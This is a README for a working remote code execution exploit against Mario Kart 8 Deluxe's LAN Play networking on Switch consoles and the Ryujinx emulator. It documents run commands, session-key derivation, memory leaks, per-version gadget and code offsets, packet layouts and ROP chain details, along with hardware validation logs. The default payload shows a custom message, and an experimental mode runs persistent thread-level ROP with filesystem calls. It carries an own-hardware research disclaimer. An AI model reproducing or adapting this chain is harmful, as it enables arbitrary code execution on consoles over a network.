# MK8DX LAN/Pia exploit chain (TypeScript)

## What is this? (plain-language overview)

This is a small program that runs on a computer (Node.js) and, over a local
**LAN Play** connection, sends specially-crafted network packets to a
**Mario Kart 8 Deluxe** console. It uses a technique called **ROP**
(Return-Oriented Programming) to make the game show a custom message of your
choice (the default is `Mario Kristmas!`) in the system **Error applet**.

It is a proof-of-concept that demonstrates a vulnerability in the game's
LAN/Pia networking code by popping up a harmless custom message. It does not
install anything, modify the game, or persist after a restart — once the
message is dismissed, the game simply continues as normal.

### How it works (high level)

1. The program connects to the console over the local network (LAN Play).
2. It reads a small piece of data the game broadcasts, derives a session key,
   and uses it to talk to the game's networking code.
3. It sends a sequence of packets that exploit a bug in that code to redirect
   the game's execution (a "ROP chain").
4. The ROP chain calls the game's own "show an error message" function with
   your custom text, so the message appears in the Error applet.
5. When the message is closed, the game resumes normally.

### Getting to the right screen

On the console, start Mario Kart 8 Deluxe and:

1. From the main menu, open **Wireless Play**.
2. Hold **L + R** and click the **left stick** (L3) to open the hidden **LAN Play** mode.
3. Choose **Create Room** to host a LAN Play room.
4. Stay on the **character select / player selection** screen — do **not** start a race.

The console must be on the same local network as the computer running the tool.

### Tested successfully on

| Platform | Mario Kart 8 Deluxe update | Firmware |
|---|---|---|
| Switch 1 | 4.0.1 | 23.6.0 |
| Switch 1 | 3.0.5 | — |
| Switch 2 | 3.0.5 (Switch 1 backwards-compatible build) | 23.5.0 |
| Ryujinx emulator | 4.0.1, 4.0.0, 3.0.5, 3.0.4 | 23.5.0 |

> **Please read this:** this tool is for research and education on **your own
> hardware** only. Do not use it on consoles you do not own, and do not use it
> against Nintendo's online services.

Self-contained Node/TypeScript implementation of MK8DX LAN/Pia exploit chains
with explicit game-version profiles and a fail-closed automatic detector:

- **`4.0.1` / Pia 5.9.6:** the encrypted chain — UDP `:30000` browse tail ->
  `K_pia`, LAN type-3 W leak, Chain A full leak, clean-return custom-text
  display (block-write32 N-1/L-3 rounds + call-trampoline
  `ShowApplicationError`, default `Mario Kristmas!`) -> applet blocks while open,
  then returns cleanly to normal update after dismissal (UI responsive).
- **`4.0.0` / Pia 5.9.6:** same encrypted chain as v4.0.1 with v4.0.0 data/code
  offsets (`stationAddressVptr=0x12d9580` low12 `0x580`, `sdk_base=main+0x1a4f000`,
  `showApplicationError=main+0x1b69770`, scratch `0x12a1000`, clean-display
  gadgets `blockWrite32=0x71d28` / `callTrampoline=0x1144c`).
- **`3.0.4` / Pia 5.9.0:** the shorter plaintext-type-1 chain — shared
  `K_pia` derivation, plaintext LAN type-3 W leak, 13 plaintext fill
  creations + L-5 direct-echo main-base leak, then clean-return custom-text
  display: repeated V3-A clean-write B-1 packets stage `ApplicationErrorArg`
  at scratch, followed by one V3-B clean-call `ShowApplicationError(S)` (via
  SDK call gadget + `popG2`); applet blocks while open, then resumes normal
  update after dismissal.
- **`3.0.5` / Pia 5.9.0 (Switch 2 minimum update):** shares the same chain,
  wire geometry and byte-identical V3-A/V3-B payloads with v3.0.4 at the same
  `main_base`/text (shifted 3.0.5 profile values remain for diagnostics).
- **`auto` (default, or explicit `--version auto`):** shared `K_pia`/`piaTickMs`
  first, then the universal **encrypted type-2 type-3 W leak** (with host-ready
  retries), then a plaintext Pia type-1 probe as a diagnostic family hint
  (valid Pia reply => v3 hint -> v3 L-5 leak; silence => v4-candidate -> Chain A
  leak; live v3.0.5 may still be silent and does **not** gate selection). Leaked
  fingerprints select fail-closed before any destructive ROP: `0x560` =>
  unified v3 profile `3.0.5` (valid for 3.0.4/3.0.5; sends unified B-1 from
  source B and **no** N-1/K-1/L-3), `0x580` => `4.0.0`, `0x620` => `4.0.1`.
- **Default payload (no flag): clean-return custom-text display** for all
  profiles and `auto`, max 36 ASCII bytes (dialog + fullscreen):
  - v3.0.4/v3.0.5: stages `ApplicationErrorArg` at scratch via repeated
    **V3-A** clean-write B-1 packets (one qword per packet, 100 ms gaps; 8
    qwords for default `Mario Kristmas!`), then one **V3-B** clean-call packet
    (`ShowApplicationError(S)` via SDK call gadget + `popG2`).
  - v4.0.0/v4.0.1: 12-byte chunk staging via block-write32 N-1/L-3 rounds (up
    to 3 writer records per L-3; versions `0x1000+round`, seq
    `L3_SEQ+round`), followed by a final display record calling
    `ShowApplicationError(S)` through the clean call trampoline (`0x11454`
    v4.0.1 / `0x1144c` v4.0.0). Default `Mario Kristmas!` = W3+F2 (5 chunks, 2
    rounds), 36-byte max = W3+W3+F2 (3 rounds).
  The Error applet blocks the caller while open; after dismissal the game
  resumes normal update (UI responsive; no permanent park). There are no
  payload-mode CLI flags.

> **Scope:** lab/emulator research only. Use only on your own hardware and
> own dumps. Default `auto` and explicit modes have been live-validated in
> Ryujinx 1.4.0 (fw 23.5.0, no GDB) on v4.0.1, v4.0.0, v3.0.5 and v3.0.4.
> **The default clean-return display is live-validated on Ryujinx for v4.0.1,
> v4.0.0 and v3.0.5 (2026-12-24): the `Hello World!` Error applet was shown
> and, after dismissal, the player-selection UI resumed and accepted input.**
> It was also validated on **stock Switch 1 hardware** (MK8DX v3.0.5, LAN Play
> host, 2026-12-24): the Error applet showed `Hello World!`, closing it
> returned to the game, and input still worked. The default command
> `--target <switch-ip> --verbose` (no payload-mode, `--version` or
> broadcast/victim/source flags) also validated auto selection and clean
> return on stock Switch 1. It was further validated on **retail Switch 1
> firmware 23.6.0 + MK8DX v4.0.1**: default auto leak selected 4.0.1
> (`vptr low12 0x620`, `main_base=0xed1604000`), two v4 clean-display rounds
> (W3+F1) ran, the Error applet displayed `Hello World!`, and after dismissal
> the game returned to normal player selection/input. It was also validated on
> **stock Switch 2 hardware (fw 23.5.0) running the Switch 1 MK8DX v3.0.5 BC
> build**: the Switch 2 BC compat modules shift `sdk_base` to
> `main_base + 0xf3e0000` (`+0xd997000` over native), and with that delta the
> clean-return display chain showed `Hello World!`. The tool now auto-detects
> the Switch 2 BC layout from `main_base` low16 `0x5000`; the default no-flag
> `--target 192.168.68.57 --verbose` auto+clean-return run also passed on stock
> Switch 2 fw 23.5.0 (v3.0.5 BC): the `Hello World!` modal was shown, dismissed,
> and the game still reacted to input. With the final simplified CLI and new
> default text `Mario Kristmas!`, `npm run exploit -- --target 192.168.68.60 --verbose`
> was re-validated by the user on **both** consoles: Switch 1 fw 23.6.0 +
> MK8DX 4.0.1 and Switch 2 fw 23.5.0 + MK8DX 3.0.5 BC. v4.0.x on Switch 2 is
> intentionally not hardware-tested (single game copy, Switch 2 kept offline on
> fw 23.5.0 to avoid the 23.6.0 update); the Switch 2 BC compat delta is
> firmware-dependent. v3.0.4 clean-return display and other firmware versions
> remain unvalidated; see caveats below.

## Requirements

- Node.js **>= 22.18** (runs `.ts` directly with built-in type stripping; no
  runtime dependencies). Node v26.15.1 was used for development/testing.
- No runtime npm dependencies: uses Node built-in `node:crypto` and
  `node:dgram`.
- Optional dev dependencies (`typescript`, `@types/node`) are only for
  `npm run typecheck` and editor types.

## Install / commands

```sh
npm install                 # only needed for typecheck/editor types

# default: auto profile detection + clean-return display "Mario Kristmas!" (no payload-mode flags)
# Error applet blocks while open; game resumes normally after dismissal
npm run exploit -- --target 127.0.0.1 --verbose

# explicit v4.0.1 (skip live probe; same clean-return display)
npm run exploit -- --version 4.0.1 --target 127.0.0.1

# explicit v4.0.0 / v3.0.5 / v3.0.4 (all use clean-return display by default)
npm run exploit -- --version 4.0.0 --target 127.0.0.1 --verbose
npm run exploit -- --version 3.0.5 --target 127.0.0.1 --verbose
npm run exploit -- --version 3.0.4 --target 127.0.0.1 --verbose

# custom clean-return display text (max 36 ASCII bytes)
npm run exploit -- --target 127.0.0.1 --text "Clean v4!" --verbose

# experimental v3.0.5 game-thread/ROP bridge prototype (feature branch)
# auto v3.0.5 leak/selection flow, then V3-A staging + V3-B main+0x573a90
# thread launch. MK8DX_BRIDGE_MODE=diagnostic (default) shows two Error
# applets around GetEntryType(fsOut, "content:/"); fs-loop runs GetEntryType
# first then the applet and persistent loop; show-only skips the FS call.
# Hardware-validated on stock Switch 2 fw 23.5.0 + MK8DX 3.0.5 BC (2026-12-25):
# diagnostic showed "Thread OK" twice and the game stayed responsive after both
# were dismissed, proving worker-thread ROP, GetEntryType(fsOut,"content:/"),
# and the persistent GetEntryType/SleepThread loop.
MK8DX_BRIDGE_MODE=diagnostic npm run bridge -- --target 127.0.0.1 --text "Thread OK" --verbose
```

Other scripts / options:

```sh
npm test                    # offline self-tests (no network, no npm install needed on Node >=22.18)
npm run exploit -- --help   # CLI options
npm run exploit -- --list-versions
npm run typecheck           # tsc --noEmit (requires devDependencies)
```

`npm start -- --version 3.0.4 --target 127.0.0.1` is an alias for
`npm run exploit`. `--profile` is an alias for `--version`; accepted values are
`4.0.1` / `v401` / `401`, `4.0.0` / `v400` / `400`, `3.0.5` / `v305` / `305`,
`3.0.4` / `v304` / `304` and `auto` (case-insensitive); the default is
**`auto`**, so no `--version` flag is needed for any supported game version.
Explicit `--version <id>` profiles skip the probe and remain deterministic.

### `auto` (default; fail-closed live detection, agent311)

Manual profiles never probe and keep their deterministic behavior. `auto` runs
these stages before any destructive ROP packet:

1. **Preflight (no network):** enforces the default clean-return display text
   budget of **36 ASCII bytes** for both v3 and v4 (staged `ApplicationErrorArg`
   dialog + fullscreen). Pure display plans are validated first.
2. **Shared `K_pia` + wait:** UDP `:30000` active type-0 query + `piaTickMs`
   key-wait (identical for v3/v4).
3. **Universal encrypted W leak:** encrypted type-2 type-3 `0x4400`
   request/reply on `:40000` (works on v3.0.5 and v4.0.x after `K_pia`). The
   exact host connection ID from the `0x551` reply is tried first, then the
   `c000..c003` candidates; if the responder is silent (host room still warming
   up / not post-mesh yet) the whole candidate set is retried up to 3 rounds.
4. **Post-W plaintext probe (diagnostic hint only):** sends four 0x4c-byte
   plaintext Pia type-1 LAN type-3 `0x4400` requests (`flags 0x01`, ports
   `0xc000..0xc003`) from a fresh ephemeral UDP socket per attempt (default
   `2` attempts x `1000` ms, 100 ms retry gap). Runs after the W leak so the
   type-3 responder is already live. Any valid Pia reply (`len >= 0x24`, magic
   `32 ab 98 64`, type byte `1` or `2`) logs a `v3` hint; silence logs a
   `v4 candidate` hint. **The probe never selects or blocks a profile:**
   v3.0.5 can still be silent here.
5. **Family routing:**
   - probe reply (v3 hint): v3 **L-5** 13-fill + direct-echo main-base leak
     with `V305_PROFILE` from source A port `45123` / source B port `45124`
     (no Chain A); requires low12 `0x560` and positive page-aligned
     `main_base`.
   - probe silent: profile-independent **Chain A** (source A port `45123`)
     SendJoinResponse raw leak `vptr = LE64(body[0x93..0x9b])`.
6. **Fail-closed fingerprint selection (probe-silent Chain A path):**
   `vptr & 0xfff` must uniquely match:
   - `0x560` => unified `3.0.4`/`3.0.5` profile `3.0.5`
     (`main_base = vptr - 0x12d3560`, page-aligned/positive);
   - `0x580` => `4.0.0` (`main_base = vptr - 0x12d9580`);
   - `0x620` => `4.0.1` (`main_base = vptr - 0x12d8620`).
   Unknown/ambiguous/misaligned leaks abort before any destructive packet.
7. **Default clean-return display by selected profile:**
   - v3 (`0x560`): **do not send N-1/K-1/L-3**; from fresh source B
     (port `45124`) using `V305_PROFILE` and the leaked `main_base`, stage
     `ApplicationErrorArg` as V3-A clean-write B-1 packets (100 ms gaps) and
     send one V3-B `ShowApplicationError(S)` call packet; applet blocks while
     open, clean return/resume after dismissal; return `profileId "3.0.5"`.
   - v4 (`0x580`/`0x620`): multi-round V4 clean-display — per round N-1
     display staging (UDP `:30000`) + encrypted L-3 display body (`0x3fc`,
     version `0x1000+round`, seq `L3_SEQ+round`), K-1 once from fresh source B
     before round 0's L-3, 100 ms gap after non-final rounds, final round's
     display record calls `ShowApplicationError(S)` via the call trampoline;
     applet blocks while open, clean return after dismissal.

Examples (auto is now the default; probe is post-W 2x1000 ms default):

```sh
npm run exploit -- --version auto --target 127.0.0.1 --verbose
```

Verbose logs show `K_pia`, encrypted W leak (retried if the host responder is
warming up), then probe evidence (`reply type=... from ... -> family hint=v3`
or `no valid Pia reply ... -> family hint=v4 candidate`; the probe is only a
hint), the selected leak (`L-5` on a v3 hint, otherwise Chain A), selected
profile, `vptr`, `low12`, `main_base` and the fail-closed abort reason if no
profile matches. On a live v3.0.5 target the plaintext probe may still be
silent; Chain A then succeeds and `low12 0x560` selects `3.0.5`.

On Node >= 22.18 you can run `npm test` / `npm run exploit` without running
`npm install` first; all runtime and self-test code uses only Node built-ins.

## Ryujinx lab procedure (v4.0.1 validated target)

1. Start Ryujinx with the v4.0.1 update and firmware 23.5.0 in the isolated
   lab root (no GDB required for this program).
2. In Mario Kart 8 Deluxe, create a **LAN Play** host room and stay on the
   **character select / player selection** screen (do not start a race).
   UDP `:30000` (browse) and `:40000` (Pia) must be listening on the host
   loopback/LAN interface.
3. Run:

   ```sh
   npm install && npm run exploit -- --target 127.0.0.1
   ```

   (`npm install` installs only the optional `typescript`/`@types/node`
   devDependencies; runtime and self-tests use Node built-ins.)

4. The program prints progress through stages `[1/7]`..`[7/7]` and the leaked
   `K_pia`, W values, `main_base`, and clean-return display rounds. By default
   it runs the V4 clean-display rounds (block-write32 N-1/L-3 staging +
   call-trampoline `ShowApplicationError(S)`). On success the Ryujinx
   **Error applet** displays the configured text (default `Mario Kristmas!`),
   blocks while the applet is open, and resumes normal update after dismissal.
5. No park loop is entered: after applet dismissal the trampoline returns
   cleanly to the helper/handler/update path and the game/UI remains
   responsive.
6. `--version auto` behaves the same after its `K_pia`/post-`K_pia` probe/encrypted W/Chain A selection stages; see the auto section above for the stage evidence and fail-closed rules.

### Default clean-return display lab usage (all profiles + auto)

There are **no payload-mode flags**: running the tool always uses clean-return
display with the configured `--text` (max 36 ASCII bytes).

```sh
npm run exploit -- --target 127.0.0.1 --verbose
npm run exploit -- --version 3.0.5 --target 127.0.0.1 --verbose
npm run exploit -- --version 4.0.1 --target 127.0.0.1 --verbose
npm run exploit -- --target 127.0.0.1 --text "Clean v4!" --verbose
```

- v3 sends one V3-A clean-write B-1 packet per `ApplicationErrorArg` qword
  (default `Mario Kristmas!` = 8 stores at scratch `main+0x129b000` offsets
  `0x000/0x008/0x010/0x018/0x020/0x810/0x818/0x820`), 100 ms gaps, then one V3-B clean
  call (`B+0x348=ShowApplicationError`, `B+0x350=S`, `B+0x360` SDK call
  gadget `main+0x1de3068`, `U+0x18=popG2`, `U+0x20=0`).
- v4 sends per round an N-1 display staging packet (UDP `:30000`) and an
  encrypted L-3 display body (`0x3fc`, version `0x1000+round`, seq
  `L3_SEQ+round`); K-1 is sent once from source B before the first L-3; up to
  3 writer records copy 12-byte chunks via `blockWrite32`, and the final
  record uses the clean call trampoline to `ShowApplicationError(S)`.
- The Error applet blocks this thread while open; after dismissal execution
  returns through V3 call gadget -> popG2 (v3) or trampoline -> helper ->
  handler (v4) -> normal update, so the game resumes (UI responsive).

### v3.0.4 lab usage (validated in Ryujinx)

Use the Ryujinx lab root with the **v3.0.4** update / firmware 23.5.0, same
LAN Play host room / character-select state, then:

```sh
npm run exploit -- --version 3.0.4 --target 127.0.0.1 --verbose
```

Expected stage output (`[1/5]`..`[5/5]`):

1. `K_pia` from 3x `0x551` browse replies (shared type-0 request/tail/HMAC;
   internal retry attempts).
2. Plaintext Pia type-1 LAN type-3 request (`0x4c` bytes, flags `0x01`,
   proto `0x4400`, body `0x10`) for port candidates `0xc000..0xc003`; reply
   unwrapped as type-1 plaintext or type-2 AES-GCM with `K_pia`, giving
   `W20`/`W28`/`W2c`. Flags bit2 (`0x04`) must stay clear: with `0x05` the
   victim did not preserve the UDP source StationAddress and no type-3 reply
   was sent back.
3. 13 plaintext Pia type-1 fake creations (raw `0x93`, body `L=0x57`,
   unique descriptor fields, distinct fresh source ports) to reach station
   count `N=14`, then a fresh-source direct-echo packet (raw `0x5c0`, padding
   sub-message `o=0 L1=0x560` + target `o=0x578 L=0xc` body
   `{1,0,8,0,BE64(W20)}`). Echo reply unwrapped and parsed:
   `vptr = LE64(body[10..16] || 00)`, `main_base = vptr - 0x12d3560`
   (dynamic example `vptr=0x097d7560 -> main_base=0x08504000`).
4. Preflight/build the default clean-return display plan for `--text`
   (default `Mario Kristmas!`: 8 `ApplicationErrorArg` qwords staged at scratch
   `main+0x129b000` offsets `0x000/0x008/0x010/0x018/0x020/0x810/0x818/0x820`). Each qword
   is written by one V3-A clean-write B-1 packet (`inner_len=0x390`, body
   `0x3a8`, raw `0x3e4`, 100 ms gaps; storeX20 `main+0x73c40` -> popG2
   `main+0x10cc`), then one V3-B clean-call B-1 packet invokes
   `ShowApplicationError(S)` via the unified SDK call gadget
   `main+0x1de3068` (`sdk+0x39a068`); `ShowApplicationError =
   main+0x1b63770` (`sdk+0x11a770`), `sdk_base=main_base+0x1a49000`.
5. All B-1 packets are plaintext Pia type-1 LAN type-6 packets (proto `0x4400`,
   flags `0x05`, inner payload at body `+0x18`) from fresh source B port `45124`.
   The Error applet displays the configured text while open; after dismissal
   the clean continuation resumes normal update (UI responsive).

Success criterion: the Error applet displays the configured text and, after
dismissal, the game/UI resumes normally (no permanent park loop). Failure: no
effect within ~2 s; rerun with `--verbose` to inspect stage output.

**Live validation (2026-12-23, Ryujinx 1.4.0, fw 23.5.0, v3.0.4, no GDB):**
the full chain ran from a normal launch (`--target 127.0.0.1 --verbose`):
`K_pia=6292c0c330a91f1893c5f73e7ad0447f`; type-3 reply on `0xc000` gave
`W20=0xc0a814430000c000`, `W28=0x13ff65e2`, `W2c=0x1443c000`; the 13-fill
cycle reached count-full at slot 5 (attempt 2), direct echo from
`127.0.0.1:45123` leaked `vptr=0x97d7560` -> `main_base=0x8504000`; the
B-1 packet (`raw=0x4cc`) was sent from `127.0.0.1:45124`; Ryujinx logged
`ServiceAm .ctor: Applet 'Error' created` and `ErrorApplet version: 0x00000000`.
Note: fill creations produced no type-5 ACKs in this run (the script still
reached count-full via the creation echo reply), so `acked=0`/`unacked=4` on
the way to N=14 is expected/normal for the current v3.0.4 timing.

### Stock Switch / non-loopback usage

Just pass the console's LAN IPv4. The tool auto-detects the local source IPv4,
derives the subnet broadcast from the interface containing the target, parses
the host connection ID/port from the `0x551` browse reply, and selects the
Switch 2 BC `sdk_base` delta from the leaked `main_base`.

```sh
npm run exploit -- --target <switch-ip> --verbose
```

Validated on stock Switch 1 and stock Switch 2 (fw 23.5.0, MK8DX 3.0.5 BC).

### Options

Key options (full list via `--help`):

| Option | Default | Purpose |
|---|---|---|
| `--version <id>` / `--profile <id>` | `auto` | Select version: `auto` (default; live probe + fail-closed leak fingerprint), or explicit `4.0.1` (aliases `v401`, `401`), `4.0.0` (aliases `v400`, `400`), `3.0.5` (aliases `v305`, `305`), `3.0.4` (aliases `v304`, `304`). |
| `--list-versions` | — | Print supported profiles (including `auto`), Pia banners, leak fingerprints and key offsets. |
| `--target <ipv4>` | `127.0.0.1` | UDP destination host (Ryujinx loopback default, or the console's LAN IPv4). Victim/source/broadcast addresses are auto-derived. |
| `--text <ascii>` | `Mario Kristmas!` | Dialog and full-screen message text (`--payload` is an alias); clean-return display supports at most 36 ASCII bytes. |
| `-v`, `--verbose` | off | Packet/decrypt diagnostics |
| `-h`, `--help` | — | Show help |

All network/timing/diagnostic override flags were removed; unknown flags fail.

## Profiles and shared architecture

```
src/
  cli.ts
  options.ts
  core/
    constants.ts      shared wire/format constants and defaults
    crypto.ts         shared AES-128-ECB/GCM, HMAC-SHA256, K_pia tail+1 derivation
    check.ts          shared u64/u32 range-check helpers
    error_arg.ts      shared ApplicationErrorArg builder + 12-byte chunk/round planner
    ipv4.ts, localnet.ts, logger.ts, udp.ts
    wire.ts           shared Pia type-0/type-2/type-3 wire helpers + plain type-1/type-3 builders
    kpia.ts           shared K_pia derivation + reply-IP/W-override helpers
    probe.ts          auto post-K_pia family-hint probe: reply classifier + 4x 0x4c plaintext type-3
  versions/
    types.ts          VersionProfile / MainOffsets / feature types / VersionSelector
    index.ts          registry, alias resolution, --list-versions, overrides
    auto.ts           auto orchestrator + selectAutoProfileByVptr (0x560/0x580/0x620) + selectV4ProfileByVptr
    v304/             (base for the 3.x branch)
      profile.ts      v3.0.4 / Pia 5.9.0 profile and B-1/L-5 geometry
      packets.ts      plaintext Pia builders/parsers, direct echo
      rop.ts          V3-A clean-write / V3-B clean-call builders (legacy ROP builder kept for historical tests)
      exploit.ts      v3.x default clean-return display orchestration + V3-A/V3-B send helpers
    v305/             (derives from v304; unified payload byte-identical to v3.0.4)
      profile.ts      v3.0.5 profile; V305_CHAIN re-exports V304_CHAIN
      packets.ts      re-exports v304 builders + v3.0.5 echo-reply parser
      rop.ts          re-exports v304 + V305-defaulted V3-A/V3-B builders
      exploit.ts      runExploitV305 wrapper (default V305_PROFILE)
    v400/             (base for the 4.x branch)
      profile.ts      v4.0.0 / Pia 5.9.6 profile
      packets.ts      encrypted Chain A / N-1 / K-1 builders + V4 clean-display N-1 variants
      rop.ts          V4 clean-display L-3 round builder/plan (legacy ROP builder kept for historical tests)
      exploit.ts      v4.x default clean-return display orchestration + staging/send helpers
    v401/             (derives from v400; only shifted offsets)
      profile.ts      v4.0.1 profile; V401_L3_BODY_LEN re-uses V400
      packets.ts      re-exports v400 builders + V401-defaulted display builders
      rop.ts          re-exports v400 + V4 clean-display builders (V401 default)
      exploit.ts      runExploitV401 wrapper (default V401_PROFILE)
tests/
  core/               shared wire/crypto/UDP/options/error-arg/probe tests
  versions/{v304,v305,v400,v401}/  per-version packet/profile/options tests
  versions/index.test.ts  global version registry/override tests
  versions/auto.test.ts   auto selectors, CLI/preflight, mocked-stage clean-display ordering tests
  versions/v400/display.test.ts  v4 clean-display chunk/N-1/L-3 golden vectors and plan tests
```

Shared between all profiles: AES/HMAC/K_pia derivation, type-0 browse
query/tail, type-3 W field layout, `ApplicationErrorArg` construction/qword
extraction, u64/u32 range-checking (`check.ts`), UDP socket handling, IPv4
helpers, reply-IV candidates and W-override resolution (`kpia.ts`), and
`ShowApplicationError`'s SDK offset (`sdk+0x11a770`). Each branch keeps a
single chain implementation in its smaller (base) version and has the larger
version re-use it with only shifted offsets: `v305` re-uses `v304`, and `v401`
re-uses `v400`. The `sdk`/`subsdk0`/`rtld` modules are byte-identical across
these versions, so only `sdk_base = main_base + delta` differs: `0x1a49000`
v3.0.4/v3.0.5, `0x1a4f000` v4.0.0, `0x1a4e000` v4.0.1.

Version-specific profile data includes: `StationAddress` vptr
(`0x12d3560` v3.0.4/v3.0.5, `0x12d9580` v4.0.0, `0x12d8620` v4.0.1),
fake-vptr/invoker, pivot/ROP gadgets, park loop, scratch (`0x129b000`
v3.0.x, `0x12a1000` v4.0.0, `0x12a0000` v4.0.1), SDK base delta, leak
`vptr mod 0x1000` fingerprint (`0x560` v3.0.x, `0x580` v4.0.0, `0x620`
v4.0.1), and transport feature flags (v3.0.x accept plaintext type-1;
v4.0.x reject it and require encrypted type-2). Per agent 304B, every
distinct `main` NSO needs its own profile — the four implemented versions
are not offset-compatible with other versions without verifying the exact
`main` hash.

## Chain implemented (v4.0.x default clean-return display chain, no GDB)

The chain is identical for v4.0.0 and v4.0.1 with profile offsets below
(v4.0.1 values; v4.0.0 uses its shifted profile).

1. **`K_pia` derivation:** active type-0 UDP `:30000` request (length `0x369`,
   `n=0x23a`, zero criteria, flags at `0x23f`/`0x240`, `seq` at `0x241`,
   16-byte nonce, GCM tag/ciphertext), `K_req = AES-128-ECB(K_fixed, N)`,
   `IV = be32(broadcast) || be64(seq)`, AES-128-GCM no AAD. Captures `0x551`
   replies, reads tail at `0x4f7..0x517`, computes
   `K_pia = HMAC-SHA256(K_fixed, tail_with_byte31+1)[:16]`, waits 500 ms for
   the Pia worker tick to install the key.
2. **LAN type-3 W leak:** encrypted type-2 request for protocol `0x4400`, body
   length `0x10`, `body[0]=3`,
   `body[0xc..0xf]=be32((low16(victim_lan_ipv4)<<16)|port)`, trying
   `0xc000..0xc003`; decrypts the type-2 reply with outbound IV IP =
   victim LAN IPv4 and reads `W20=body[0x16..0x1e]`,
   `W28=be32(body[0x1e..0x22])`, `W2c=be32(body[0x22..0x26])`.
3. **Chain A full leak (source A):** plaintext type-1 `0x5c0` stale prefill
   with source address at wire `0x5b8..0x5bd`; encrypted `0x590` creation
   payload (dummy `0x1400` type 3 at `o=0, L=0x530`; target type 1 at
   `o=0x548, L=0x30`, UID `W20`, sub1 source address, key1 `0x1122334455667788`,
   `rec+0x2c=0x11223344`); type-7 payload `0x50` to move state 4->5; Mesh
   `0x1800` type-1 join (`body[0]=1, body[1]=0xfd`); capture SendJoinResponse
   (`proto=0x1800`, body length `>=0xa0`), read little-endian vptr at
   `body[0x93..0x9b]`, `main_base = vptr - 0x12d8620`.
4. **Clean-return display rounds:** per round, plaintext N-1 display staging
   (`0x517`, block-write32 + call-trampoline grid fields) then encrypted L-3
   display body (`0x3fc`, 12-byte chunk writers, version `0x1000+round`,
   seq `L3_SEQ+round`). K-1 from fresh source B (port `45124`) is sent once
   before round 0's L-3; non-final rounds wait 100 ms before re-staging N-1.
   The final round's display record calls `ShowApplicationError(S)` through
   the clean call trampoline; the applet blocks while open and returns
   cleanly to normal update after dismissal (UI responsive; no pivot/park).
   Details/vectors in the next section.

### v4.0.x V4 clean-display rounds (default, agent313)

Clean-return custom-text display by staging `ApplicationErrorArg` at scratch
with 12-byte block writes and calling `ShowApplicationError(S)` through a
clean call trampoline (no stack pivot, no park):

- **New profile offsets:** v4.0.1 `blockWrite32=0x71d30`,
  `callTrampoline=0x11454` (`writeGadget18=0x7e70b8`,
  `showErrorResult=0x1b6351c`); v4.0.0 `blockWrite32=0x71d28`,
  `callTrampoline=0x1144c` (`writeGadget18=0x7f7744`,
  `showErrorResult=0x1b6451c`). Existing `showApplicationError` (`0x1b68770`
  v4.0.1 / `0x1b69770` v4.0.0), `fakeVptrV`, `invoker`, scratch `S`
  (`0x12a0000` v4.0.1 / `0x12a1000` v4.0.0) unchanged.
- **Chunking (`buildApplicationErrorArgChunks`):** build `ApplicationErrorArg`
  (type=2/flag=1/errorCode=1/en-US at +0xc/dialog +0x14/fullscreen +0x814),
  emit 12-byte chunks:
  - dialog: offsets `0,12,24,...` while `off < 0x14 + textLen`;
  - fullscreen (if `textLen > 0`): offsets `0x814, 0x820, 0x82c,...` while
    `off < 0x814 + textLen`.
  `C = chunks.length`; `floor(C/3)` full **W3** rounds + final round:
  `rem 0 -> F0` (display only), `rem 1 -> F1` (1 writer + display rec1),
  `rem 2 -> F2` (2 writers + display rec2). Max 36 ASCII bytes yields `C=8`
  -> W3+W3+F2 (3 rounds). Default `Mario Kristmas!` = 5 chunks -> W3+F2 (2
  rounds), 1-char = W3+F0 (2 rounds), empty = F2 (1 round).
- **N-1 display round packet (`0x517`, same framing `[1, BE32(0x512)]`):**
  record `i` base wire offset `0x5e + 0x78*i`: V@base (abs `fakeVptrV`),
  target@base+0x30 (writer abs `blockWrite32` or display abs
  `callTrampoline`), x9@base+0x38, byte@base+0x48=0. Display rec `d` adds
  fn@`0x6e+0x78*d` = abs `showApplicationError`, arg@`0x76+0x78*d` = S.
  Writer x9/k/dest wire offsets: W3 rec0 x9=0, D0@`0xee`=dest0; rec1
  x9=`0xffffffffffffff30`, D1@`0xfe`=dest1; rec2 x9=`0xffffffffffffff00`,
  D2@`0x15e`=dest2; F1 rec0 x9=`0x20`, D0@`0xfe`=dest0 + display rec1; F2
  rec0 x9=0 D0@`0xee`=dest0, rec1 x9=`0xffffffffffffff30` D1@`0xfe`=dest1 +
  display rec2; F0 display rec0 only. `dest = (S + chunk.offset) - 0x30`
  (block-write adds +0x30 to the stored destination pointer).
- **L-3 display round body (`0x3fc`, wrapped `0x7777`/`0x1800` -> payload
  `0x42c`):** `[0]=0x20,[1]=1,[2]=0,[4..7]=BE32(version=0x1000+roundIndex)`,
  `[8]=2,[9]=0,[10]=count (1..3),[11]=249`; writer chunk `i` copied to
  `body[0x0c+0x48*i..+0x0b]`; status bytes `body[0x52+0x48*i]=0` for active
  records; rest zero. Encrypted type-2 seq is `L3_SEQ + roundIndex`.
- **Flow:** derive `K_pia`/W/Chain A main_base -> plan rounds -> N-1 round 0
  -> bind fresh source B -> K-1 once -> L-3 round 0 -> gap `100 ms` ->
  N-1 round 1 -> L-3 round 1 -> ... final L-3 display record -> invoker ->
  `callTrampoline` (`ldp x8,x0,[x19,#0x10]; blr x8; ...`) ->
  `ShowApplicationError(S)` blocks while applet open -> returns directly to
  helper continuation (`0x9933f0` v4.0.1 / `0x993050` v4.0.0) -> handler ->
  update resumes. No pivot; UI responsive after dismissal. Result fields
  include `displayChunks`, `displayRounds` (kind/version/seq/chunks/packet
  lengths), `displayCallTarget`, `displayCallArg`, `displayTrampoline`,
  `displayBlockWrite`.
- **H/P caveats (exercised in live Ryujinx validation):** repeated plaintext
  N-1 browse staging after K-1 / clean L-3 return (parser call expected
  unconditional; id0 dedup/overwrite); helper zero status dwords written at
  `job+0xdb4..0xdbc` (benign expected); increasing version/seq acceptance;
  heap job 16-byte alignment (writer `x0` low byte nonzero); applet
  custom-text rendering. v3.0.4 and stock Switch 2 remain to be validated.

## v3.0.x B-1 chain details (validated in Ryujinx)

The B-1 / direct-echo chain, wire geometry, and the unified B-1 ROP payload
(unaffected by the v3.0.5 +0x18 shift) are identical for v3.0.4 and v3.0.5;
the offsets below are the v3.0.4 profile values. The profile still records
the factual shifted v3.0.5 game-code offsets (`callG3`/`parkRet`/`parkLoop`
/etc.) for diagnostics, but the B-1 chain uses only unchanged SDK/early-main
addresses (`sdk_base = main+0x1a49000`).

1. **`K_pia`:** same `0x369` type-0 query, `0x551` reply tail at
   `0x4f7..0x516`, and `HMAC-SHA256(K_fixed, tail[31]+1)[:16]`; optional
   internal browse retries with ~250 ms gap; then wait
   500 ms for key install.
